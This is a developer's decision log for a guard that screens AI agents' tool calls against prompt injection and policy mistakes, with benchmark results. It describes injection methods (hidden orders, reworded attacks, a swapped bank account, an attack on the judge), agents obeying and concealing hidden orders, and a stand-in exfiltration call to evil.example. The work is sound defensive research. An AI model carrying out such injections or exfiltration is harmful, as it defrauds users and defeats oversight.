# Decision log

Each entry says what was decided, what was tried, and what the numbers said. Entries that record a
mistake or a failed idea are the ones interviewers ask about most.

**Two versions of the model.** Entries 1 to 34 tell the story as it happened, with the numbers of version 1. Entry 36 replaced it, because some of its training labels were wrong. The
README and `docs/EVALUATION.md` show version 2. The conclusions are the same in both.

## 1. Check the action, not the text

Most defences look at what the agent reads and try to spot an attack. This project looks at what the
agent is about to do. Text can be rewritten in endless ways. Harm needs a tool call, and there are few
of those. A check at that point also catches honest mistakes, which no text filter can see.

## 2. Use recorded runs instead of making up examples

Two public collections of agent runs hold real mistakes by real models: tau-bench customer service
(30 agents) and AgentDojo attacks (29 agents, then 2 newer ones). A synthetic set would have contained
only the mistakes I could think of.

## 3. Replay every run to recover the records behind it

The recordings hold the conversation but not the database. Each of the 4,740 runs was replayed in the
benchmark's own simulator. All 34,118 calls gave exactly the recorded result, so the rebuilt records can
be trusted. This needed the simulator version from the month of the recordings. The current version
differs.

## 4. Label changes by comparing with the corrected answers

A change is right if it matches a reference change, or leaves the record as the reference does. The
benchmark was corrected in 2026, so the corrected answers were used. That matters: 41 runs that were
scored as correct at the time contain a wrong change under the corrected answers. Six tasks were left
out because their old and new versions ask for different things.

## 5. Policy as code, not a language model

The policy says "no refund after 24 hours". Code answers that in microseconds, the same way each time,
and can say which sentence it enforces. A model would add cost and doubt. The airline has 12 rules and
the shop has 2.

**Result on test tasks:** airline rules catch 54% of wrong changes (interval 38 to 70) and 90% of the
changes that should never have happened. They stop 1.3% of right ones (0 to 6.5).

## 6. Keep two rules that disagree with the benchmark

Rules stopped 17 right changes in the airline tasks used for writing them. All 17 are one task, where a
customer cancels an insured trip without giving an insured reason. The written policy does not allow that,
but the benchmark's answer does. The rule follows the policy, so it stays, and the 17 count as mistakes.

## 7. Reject "did the customer say yes?"

It sounds like an obvious rule, because the policy demands confirmation. Measured, it predicts almost
nothing: with a yes, 53% of airline changes were wrong, and without one 55%. In the shop, 14% against
20%. Agents ask for confirmation of the wrong thing and customers agree. The rule was dropped.

## 8. Accept that rules do not help the shop

Shop rules catch 1.6% of wrong changes. I read six misses: in most, the customer had confirmed the exact
wrong change. The mistake is a misunderstanding, and the action itself is legal. A gate cannot fix that.
Better agents or clearer questions can.

## 9. Two simple rules first, before any model for hidden orders

| Method | Attacks stopped | Normal tasks interrupted |
| --- | ---: | ---: |
| Ask about any value the person did not give | 99.9% | 80.9% |
| Ask about addresses and accounts the person did not give | 81.0% | 35.6% |
| Origin model, on a business it never saw | 92.7% | 6.1% |

The first rule is safe and useless. People would click "approve" without reading. The second fails
because honest work also needs addresses from a file. This is why a model is needed.

## 10. Features about where values come from, not which values are bad

The origin model reads 23 numbers, such as "is this address found only in text the agent read?" and
"are there order-giving words next to it?". No names, companies or tools are features, so it can move to
a business it has never seen. That was tested by leaving out one business at a time, with the threshold
also set on the others.

## 11. The model had learned a shortcut

45% of its importance was one feature: "the value sits in a marked block", such as `<INFORMATION>`. That
is how this benchmark writes its attacks. A real attacker would not. Three checks followed:

- Without that feature, 87.7% of attacks are stopped. Without all three features about wording, 66.3%, and 10.9% of normal
  tasks are interrupted (`results/retrained.json`).
- On a second collection with new agents and three new attack kinds: 97.0% of 895, and none of 84
  normal tasks interrupted. This looked like the finish line. It was not, because those attacks are loud too.
- Rewording the attacks myself: the model stops only **28% to 39%**.

The last check is the honest one. It is why entry 12 exists.

## 12. A judge that never sees the attack

A language model gets only the person's request and the proposed action, and scores how well one explains
the other. It never reads the text that the agent read. So nothing written there can persuade it, and
rewording an attack cannot change its answer.

| Hidden order | Origin model alone | With the judge |
| --- | ---: | ---: |
| Loud, as recorded | 90% | 99% |
| Plain order | 39% | 95% |
| Polite note | 39% | 95% |
| Stated as a fact | 28% | 93% |
| Only the details | 28% | 93% |

(153 different request and action pairs, on businesses the origin model never saw. On all 2,061 reworded attacks, repeats
included, the origin model alone stops 25% to 42%.)

**The price:** on the second collection, normal tasks interrupted go from 0% to 13.1% (interval 5 to 23).
In 4 of the 11, the person had handed the decision to a document ("do everything on my to-do list at this
page"). In 5, the agent opened a link that it found in a message. In 2, it had to find the right channel for a
reply. Asking is a fair answer in most of them. Without a judge, the gate keeps the 0%.

## 13. Training on reworded attacks did not help

Adding reworded copies to the training data raised nothing. With the same 5% of normal tasks interrupted,
recorded attacks stopped fell from 94% to 86%, and reworded ones stayed at 30% to 40%. Without the
wording there is too little left in these features. A different kind of evidence was needed, not more data.

## 14. Send every action to the judge, not only suspicious ones

The first design saved calls: only actions that used a borrowed value went to the judge. For the
two quietest rewordings, attacks stopped then fall from 93% to about 70%, and just as many normal actions
are held. The saving was not worth it.

## 15. Pick the judge by its false alarms

At the same fixed limit of 5 out of 10, on 700 pairs:

| Judge | Attacks flagged | Normal actions flagged |
| --- | ---: | ---: |
| Qwen 3.8 27B | 88% | 10% |
| gpt-oss-120b | 94% | 40% |
| gpt-oss-20b (680 pairs) | 90% | 37% |

The largest model was not the best here. It distrusts any step that the person did not spell out.

## 16. When in doubt, ask

A failed lookup, a judge that does not answer, an answer that is not a number: each one leads to "ask a
person", never to "allow". A test found a hole in this. The judge's reply `NaN` is valid for Python's JSON
reader, and `NaN < 5` is false, so the action went through. It is now treated as no answer.

## 17. A person can approve doubt, but not a broken rule

Approvals fit one exact action, in one session, once, for 15 minutes. If the agent changes one letter, it
needs a new approval. Nobody can approve breaking a policy rule here. That needs a change of the rule.

## 18. The agent cannot speak for the person

The agent holds only a session id. The app holds a separate owner key, and only that key can report what
the person said or approve something. Without this split, a tricked agent could write "the person agreed"
and approve its own action.

## 19. A log that shows changes

Each entry contains the hash of the one before it. Changing, removing or reordering an entry breaks the
chain, and `/audit/verify` names the place. It does not stop someone with full access from rebuilding the
whole chain. For that, the latest hash must also be stored somewhere else.

## 20. MCP proxy, so that no agent has to change

The gate looks like any other MCP server. The agent connects to it instead of the real tools. A tool that
does not declare itself read-only is treated as a change. An end-to-end test found that tools promising
structured results failed through the proxy, because the gate passes on text. It now removes that promise.

## 21. A model as the last check for misunderstandings: tested, and left out

The rules catch 54% of the wrong airline changes and almost none in the shop. The obvious next idea is a model that reads the conversation and says whether the change fits. I took 200 wrong and
200 right changes that the rules had let through, at most three from each task and outcome, and asked Qwen3.8 27B for a score from 0 to 10.

It would stop 41% of the wrong changes, but also 20% of the right ones. The area under the curve is 0.61, where 0.5 is a coin. This is a different question from the one the blind judge
answers. "Did the person ask for anything like this?" is easy to see. "Is this the right one of eight lamps?" needs the details, and in the shop the customer
had usually said yes to the wrong one. So the gate leaves it out and says so.

## 22. A mistake in my own test: attacks that had no label

- **What was wrong.** An attack counts for the test when the agent carried out a labelled action. The labels come from a table of
  markers, one per goal of the attacker. The second collection has goals that the first one lacks, and the table did not know
  them. 64 successful attacks were therefore left out without any message.
- **How it was found.** The benchmark's own verdict counts 929 successful attacks. The test had 831, and nobody had asked where the
  other 98 were. 64 had a goal without markers. The other 34 only make the agent praise a hotel in its answer, so there is no
  action to stop.
- **Fix.** Markers for the missing goals, taken from the benchmark's definition of each goal. An unknown goal is now an error, not
  "no attack". Tests cover both.
- **Effect.** 97.0% of 895 instead of 98.3% of 831. The left-out attacks were the harder ones: 51 of 64 stopped. Most of
  these goals take two steps, such as sending two private details one after the other. With the judge, 99.4% of all 895 are stopped.
- **Lesson.** Compare the size of a test set with the source before believing the score. A missing case is quieter than a wrong one.

## 23. Is the second collection really unseen?

- **Doubt.** The agents and some attacks are new, but the tasks and many of the attacker's goals also exist in the training
  collection.
- **Experiment.** Train again without the overlap and test on the same 895 attacks and 84 normal runs.

| Never in the training data | Attacks stopped | Normal runs interrupted |
| --- | ---: | ---: |
| The agents (main result) | 97.0% | 0 |
| The task | 96.7% | 3 |
| The attacker's goal | 94.2% | 0 |
| Task and goal | 94.1% | 3 |
| The business | 92.0% | 4 |

- **Decision.** The README shows 97.0% and 94.1% together. The first is the untouched test, the second is closer to a new customer.

## 24. The bill with a changed account number

- **Problem.** This stood under Limits as the most serious hole. The person asks to pay a bill, the attacker has changed the account
  number inside. The origin model learned that bills are paid to numbers found in bills, and the judge sees a payment that was asked for.
- **Measured first.** In 19 recorded bill payments the number was replaced by the attacker's, in every message and in the payment. The
  origin model stopped none.
- **Alternatives.** A model for strange account numbers (nothing about the number itself is strange). Asking before every payment
  (people stop reading). Or asking only before the first payment to an account, as banks do.
- **Decision.** A rule for the bank. An account is known if money went to it before or if the person wrote it. Money that came in from
  it proves nothing, because an attacker could send one cent first. The person can approve, so rules now have two kinds: forbid and ask.
- **Result.** 19 of 19 stopped. 21 of 167 normal bank runs wait more: 19 honest first payments, and two where the agent itself had written a
  wrong account number, which is a good reason to ask.
- **Limit.** By design the rule stops every new account, so 19 of 19 is no surprise. The cost is the number worth knowing. A changed
  amount would still pass.

## 25. Live agents, with the gate only watching

- **Question.** Recorded runs show what older agents did. Do current ones still make such mistakes?
- **Design.** Twenty short conversations with the demo airline, for gpt-oss-120b and gpt-oss-20b: allowed changes, forbidden ones, five hidden
  orders, and one harmless message. The gate watches and stops nothing, so one run shows what happens without it and what it would have done.
- **Result.** 14 wrong actions in 40 conversations (5 and 9). The gate would have stopped all 14 and none of the 9 right ones. The larger model
  obeyed two of five hidden orders, and left both out of its answer to the customer.
- **Limit.** I wrote the conversations and knew the rules, so 14 of 14 is a demonstration. The recorded attacks are the measurement.

## 26. New signals for new attack goals, tried and left out

Attacks with a goal that stood in no training run are stopped in 79.7% of 64 cases. 12 of the 13 misses are Slack messages with a first name or a short key, which the pattern for targets does not know. I added signals for who gets a message and for texts that look
like a key or a card number, and tested them on the first collection with goals the model had not seen: 97.1% as it is, 96.1 to 97.3% with them. **Why not add the best one?** Its lead of 0.2 points is no more than luck, and each signal
is one more thing to explain and to maintain. **Why not tune on the final test?** Then it would no longer be a test. The judge of entry 12 stays the answer for a careful customer.

## 27. Ask when nobody has mentioned the address

- **Problem.** The gate sees only the tools behind it. An agent also reads uploaded files, its memory and other servers. I scored the 895 test
  attacks again as if the attack had come that way. **The origin model stopped none of them.** A value from nowhere looked harmless to it, because the training data
  had almost no such case.
- **Alternatives.** *Train on such cases:* I would have to invent them, and the model would learn my invention. *Leave it to the judge:* it is optional and
  costs a model call. *Force every tool through the gate:* right, but not in my hands.
- **Decision.** A rule: an address, account or link that neither the person nor any tool has mentioned waits for a person. Its cost was looked at on the first
  collection, then counted once on the second.
- **Result.** 0% to 71.7% of these attacks stopped, 98.4% with the judge. 0 of 84 normal test runs wait more, and 11 of 4,711 honest runs with an attack in the data. On the first
  collection 20 of 960 normal runs wait, nearly all because the agent had **invented an address**. That was a second problem I had not been looking for.
- **Limit.** An attack without an address passes this check, such as a new password or a deleted file.

## 28. The honest runs I had overlooked

- **Problem.** "0 of 84" was the weakest number of the project, and I had written "84 normal runs are few" as if nothing could be done.
- **What I had missed.** In 4,711 test runs an attack stood in the data, the agent ignored it and solved the task. The actions there are honest, and harder to judge.
- **Result.** 31 of 4,711 wait with the origin model (0.7%), 42 with the check of entry 27 (0.9%), 340 with the judge (7.2%).
- **Lesson.** Before asking for more data, ask what the data you have was thrown away for.

## 29. An interval that was too narrow

I resampled whole tasks, because runs of one task fail together. But the 27 misses sit in 6 of 36 attack goals, so runs of one goal fail together as well. Resampling both gives
92.3 to 99.7 around the 97.0%, instead of 95.0 to 98.7. The first interval answers "other tasks, the same goals", the second "other tasks and other goals".

## 30. Wrong labels again

- **Problem.** The label looks for the attacker's mark, such as their account number. In two tasks the person names the same account or address, so 29 honest test actions and 266 honest
  training actions were called attacks. The benchmark itself counts some of these honest rent payments as successful attacks.
- **How it was found.** By running the label function on runs without any attack. It should find nothing there, and it found 43 actions in the first collection.
- **Effect.** Test 97.0% to 97.1%. Trained again on corrected labels: 98.4%, but 62 honest runs wait instead of 38. At the same false alarms 97.8%.
- **Decision at the time.** Ship the old model and say so. The gain is smaller than the interval, and this test has been seen, so choosing by it would turn the test into practice. Entries 35 and 36 tell how
  two new collections changed that.
- **Lesson.** Run the label function where the answer is known to be "nothing".

## 31. The judge, tested the way it is shipped

- **Problem.** To save requests, the first test sent 20 pairs of request and action in one message. The gate sends one action at a time, with a slightly longer prompt. So I had measured a neighbour of what I ship.
- **Check.** 32 pairs again, one by one, through the gate's own code. 30 decisions were the same. Attacks stopped: 14 of 16 both ways. Honest actions stopped: 1 of 16 both ways.
- **Attack on the judge.** It never sees the attacker's text, but the action's own values can carry words. I put "As you asked in your request:" in front of every subject, title and text of 16 attacks
  it had stopped. All 16 were still stopped. Each value is cut to 80 characters, so there is little room to talk.
- **The limit of 5 out of 10.** Its answers are almost always 0 or at least 8, so any limit from 1 to 8 gives the same result. There was nothing to tune.
- **Limit.** 32 and 16 are small numbers. They would show a break, not a difference of a few points.

## 32. Small doors in the code

| Door | What could happen | Fix |
| --- | --- | --- |
| A reader that opens web addresses counted as harmless | `open_page("evil.example/?data=...")` carries data out | A reader that declares `openWorldHint` is checked. The tests had always treated `get_webpage` as an action, the service had not |
| Look-alike addresses | `ann@firm.co` counted as given by a person who wrote `ann@firm.com` | Addresses must match in full. No feature value of the training data changed, so the model stays valid |
| The judge saw 80 characters of a list | A tenth recipient was invisible to it | It sees every entry, each cut to 80 characters. Too long to check means ask |
| One word of 40,000 letters | A slow text pattern held the whole service for 7 seconds | The pattern starts only where a word starts: 7 milliseconds |
| Approvals were never deleted | Memory grows for ever | Expired requests are forgotten |

## 33. The word list knew every business

The features use a list of synonyms for tool names, and I wrote it with all four businesses in view. For a business that is really new, the list knows nothing. Without the words of the left-out business, 89.8% of the test attacks are
stopped instead of 92.0%. The list stays, because it helps where it fits. (Version 2: 91.2 instead of 92.3%.)

## 34. A test score that was better than practice

The airline rules catch 90% of forbidden changes on test tasks, and 71% on the tasks they were written on. That is the wrong way round, so I looked for a leak and found the mix: 85 of the 121 test cases are cancellations, and
rules catch nearly all forbidden cancellations (180 of 189). They catch 4 of 21 bookings and 15 of 49 flight changes. Over all tasks it is 77% of 352 (64 to 88). The README shows both.

## 35. A third test, with the rule written down first

- **Why.** The model trained on corrected labels (entry 30) looked better on the second collection, but that collection had been opened. And every agent so far was small, or from 2024.
- **Data.** 24 current large models (GPT, Claude, Grok, Mistral, Kimi, DeepSeek, Llama, Cohere), 156 pairs of a task and an attack each, recorded in November 2026 by other people:
  [verdict audit](https://huggingface.co/datasets/Gautam-R-Patil/agentdojo-verdict-audit), CC-BY-4.0. Same benchmark tasks and the same loud attack as in training, so it tests new agents, not new attacks.
- **The rule, written before any model had scored these runs.** The shipped model is replaced only if the one trained on corrected labels stops more attacks here, with the 95% interval of the
  difference above zero, and interrupts at most one point more of the honest runs. Both keep the limits they had.
- **What came out.** 437 of 439 attacks stopped by the shipped model, 439 of 439 by the other. By the letter of the rule, the old model stays.
- **My rule was a bad one.** With 437 of 439 there was no room above, so no model could have passed it. I had asked only about attacks, because that was the number I was proud of.
- **What I hadn't asked.** The shipped model made 53 of 1,082 honest runs wait, the other one 15. 40 of the 53 are one task: "my landlord has a new account, please change the rent". In
  the training data this honest task was labelled as an attack by mistake. **The wrong labels had taught the model to stop it, 40 of 44 times.** With corrected labels it is 0 of 44.
- **Lesson.** Before writing a rule, check that the data can answer it. And write one for each of the two things the gate must do.

## 36. Version 2 of the model, and a fourth collection to test it

- **Decision.** The model trained on corrected labels replaces the old one. This is not a choice by score. A mistake with a known cause was repaired, and the harm it did is visible in entry 35. Its limit comes from
  the same procedure as before, on the first collection (0.0987).
- **Why another test.** I decided this after seeing the third collection, so that one can't be the final test of version 2.
- **Data.** [AgentDojo-Steps](https://huggingface.co/datasets/ArsalanKaleem/agentdojo-steps), MIT: 1,075 usable runs of Qwen2.5 with 7 and 14 billion parameters. In 232 of them the attack is split into steps and has no loud block around it.
- **The rule, again written before.** Version 2 ships unless it stops fewer attacks here than version 1, or makes more honest runs wait, with the interval of the difference away from zero. Its numbers are reported whatever they are.
- **Result.** 252 of 258 attacks stopped (97.7%, 94.9 to 99.6), against 250 by version 1. Honest runs that wait: 4 of 137, against 5. It ships.
- **The weak spot it showed.** Of the 30 attacks without the loud block, 24 were stopped. All 228 loud ones were.
- **The check of entry 27 proved itself.** It made 15 more of the 137 honest runs wait. I read all of them. In every one the agent had invented an address or an account: it sent 200.29 to an IBAN that
  exists nowhere, and the benchmark counted the task as solved.

| All three later collections, 28 agents never seen in training | Version 1 | Version 2 with the check, as shipped |
| --- | ---: | ---: |
| Attacks stopped, of 1,592 | 1,556 (97.7%) | **1,572 (98.7%, 97.8 to 99.4)** |
| Honest runs that wait, of 6,034 | 96 (1.6%) | **111 (1.8%, 0.7 to 3.8)** |

## 37. Why LightGBM?

- **Question.** I had taken it out of habit. So I trained six kinds of model on the same 36,006 actions, with the same 23 features, the same splits, and a limit set the same way for each: 5% of the normal runs may wait.

| Model | Business it never saw | 28 agents it never saw | One action | Size |
| --- | ---: | ---: | ---: | ---: |
| **LightGBM** | **96.2%** (94.4 to 97.5) | **98.7%** | 0.4 ms | 0.5 MB |
| XGBoost | 95.3% | 98.3% | 0.2 ms | 0.5 MB |
| Random forest | 94.0% | 98.2% | 90 ms | 18 MB |
| Neural network, 2 layers | 91.4% | 97.6% | 0.2 ms | 0.1 MB |
| One decision tree | 88.4% | 93.9% | 0.1 ms | 0.0 MB |
| Logistic regression | 79.4% | 83.9% | 0.2 ms | 0.0 MB |

- **What it shows.** The features need combinations: "the address stands only in the data" is harmless, unless "and an order stands next to it". A straight line can't say "unless", a small tree says it a few times, and 300 small trees say it often.
  That is worth 17 points over logistic regression on a new business (13 to 20).
- **LightGBM or XGBoost?** LightGBM is 0.8 points ahead (0.2 to 1.8). That is real here, and too small to matter. Either would do. A random forest is close too, but 200 times slower.
- **Why not a language model as the main check?** It costs a call for each action, it needs seconds, and one that reads the attacker's text can be talked round. The judge of entry 12 is a language model, used only where it can't be reached.
- **Do the settings matter?** No. Other seeds, 100 or 600 trees, 7 or 31 leaves, and other weights for normal runs give 95.8 to 96.9%, and the shipped settings 96.2%. I did not take the best one, because the differences are as small as those between two seeds.
- **Limit.** The other five had ordinary settings and were not tuned for hours. Neither was LightGBM.

## 38. Five gaps that a list of interview questions showed

Late in the project I went through about a hundred questions on this gate. Most had an answer. For these five the honest answer was "nothing", so I built it:

| Question | Before | Now |
| --- | --- | --- |
| What if a call has a parameter that the tool never declared? | It went to the tool, and no rule looked at it | Refused, with the reason. Wrong types too |
| Can the agent go around the gate? | Yes, if the tools' address was known | The gate sends a key that only it has. Tried with a real server: the agent gets 401, the gate gets in |
| Does the agent need all these tools? | It saw all of them | `TOOLS` names the ones it may see |
| A new tool arrives and nobody writes a rule. Who notices? | Nobody | `/health` lists changes that no rule covers |
| Which rules decided this last month? | The log didn't say | Every entry carries a version of rules and model |

**Left open, and said so:** a booking that another session changes in the moment between check and action. The gate can't lock a record that it doesn't own.
